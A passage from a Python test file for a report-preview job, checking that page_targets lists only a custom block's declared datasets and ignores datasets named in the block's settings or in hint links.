            == [("page_preview", "passed")] * 2
        )
        records.finish_run(
            connection, passed.run_id, "passed", None, release_locks=False
        )
        current = rows()
        assert [(row[0], row[1], row[2]) for row in current] == [
            (path, "viewer", "dark"),
            (path, "viewer", "light"),
        ]
        assert all(str(row[5]) == passed.run_id for row in current)


def test_a_blocks_settings_let_no_query_through() -> None:
    """A script's settings are its own words, whatever the page calls them."""
    from metrics_book_runner.jobs.report_previews import page_targets

    settings = [
        {"name": "dataset", "value": "payroll"},
        {"name": "datasets", "value": ["payroll"]},
        {"name": "rules", "value": ["late"]},
    ]
    custom = {"script": "x", "datasets": ["sales"], "settings": settings}
    page = {
        "path": "overview",
        "parameter": None,
        "audience": "everyone",
        "sections": [{"title": "Sales", "blocks": [{"custom": custom}]}],
    }
    rule = {"name": "late", "metric": {"metric": "wages", "dataset": "payroll"}}
    (target,) = page_targets({"pages": [page], "alert_rules": [rule]}, ["viewer"])
    assert target["datasets"] == ["sales"]


def test_a_hints_links_let_no_query_through() -> None:
    """The api checks the same list before it hands the picture out, and it
    leaves a hint's links out (services/pages.ts, pageDatasets)."""
    from metrics_book_runner.jobs.report_previews import page_targets

    hint = {
        "hint": "Leaves out [[margin]].",
        "hint_metrics": [{"metric": "margin", "dataset": "margins"}],
    }
    custom = {"custom": {"script": "x", "datasets": ["sales"], **hint}}
    page = {
        "path": "overview",
        "parameter": None,
        "audience": "everyone",
        **hint,
        "sections": [{"title": "Sales", **hint, "blocks": [custom]}],
    }
    (target,) = page_targets({"pages": [page]}, ["viewer"])
    assert target["datasets"] == ["sales"]
